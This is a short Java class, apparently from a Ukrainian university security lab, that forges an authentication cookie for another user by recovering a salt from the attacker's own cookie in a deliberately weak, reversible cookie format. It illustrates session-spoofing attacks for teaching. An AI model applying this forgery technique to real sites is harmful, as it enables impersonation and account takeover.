package kpi.fict.bpz.rgr.v4_spoof_cookie;

/**
 * Зловмисник: маючи ВЛАСНИЙ cookie (відкритий користувач відомий), розкриває
 * «сіль» і підробляє cookie для будь-якого іншого користувача (напр., tom).
 * Працює лише над наданими рядками cookie — жодної взаємодії з чужими системами.
 */
public final class CookieForger {

  private CookieForger() {}

  public static String forge(String sampleCookie, String knownUser, String targetUser) {
    String salt;
    try {
      salt = WeakCookieCodec.recoverSalt(sampleCookie, knownUser);
    } catch (Exception notWeakFormat) {
      // Cookie не у вразливому (оборотному) форматі — техніка незастосовна;
      // зловмисник підставляє порожню сіль, і такий cookie буде відхилено.
      salt = "";
    }
    return WeakCookieCodec.encode(targetUser, salt);
  }
}
